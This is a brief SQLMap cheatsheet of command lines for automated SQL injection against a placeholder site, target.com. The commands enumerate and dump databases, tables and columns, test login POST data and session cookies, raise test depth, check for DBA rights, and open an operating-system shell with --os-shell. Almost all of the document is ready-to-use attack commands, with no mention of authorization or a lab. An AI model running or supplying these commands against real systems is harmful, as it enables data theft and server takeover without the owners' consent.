# SQLMap Cheatsheet

> **Category:** Tools & Cheatsheets  
> **Use Case:** Automated SQL Injection detection and database enumeration

---

## Basic GET Enumeration

```bash
# Test a URL parameter
sqlmap -u "http://target.com/item.php?id=1" --batch

# List databases
sqlmap -u "http://target.com/item.php?id=1" --dbs --batch

# List tables in a database
sqlmap -u "http://target.com/item.php?id=1" -D <db_name> --tables --batch

# List columns in a table
sqlmap -u "http://target.com/item.php?id=1" -D <db_name> -T <table_name> --columns --batch

# Dump table data
sqlmap -u "http://target.com/item.php?id=1" -D <db_name> -T <table_name> --dump --batch
```

---

## POST Requests, Cookies & Burp Request Files

```bash
# POST data testing
sqlmap -u "http://target.com/login.php" --data="user=admin&pass=test" --batch

# Test using a saved HTTP request from Burp Suite
sqlmap -r request.txt --dbs --batch

# Include session cookie
sqlmap -u "http://target.com/profile.php?id=1" --cookie="PHPSESSID=abc123" --dbs

# Deeper testing (Level 1-5, Risk 1-3)
sqlmap -u "http://target.com/item.php?id=1" --level=3 --risk=2 --dbs
```

---

## OS & Shell Access (If Privileged)
```bash
sqlmap -u "http://target.com/item.php?id=1" --current-user --is-dba
sqlmap -u "http://target.com/item.php?id=1" --os-shell
```
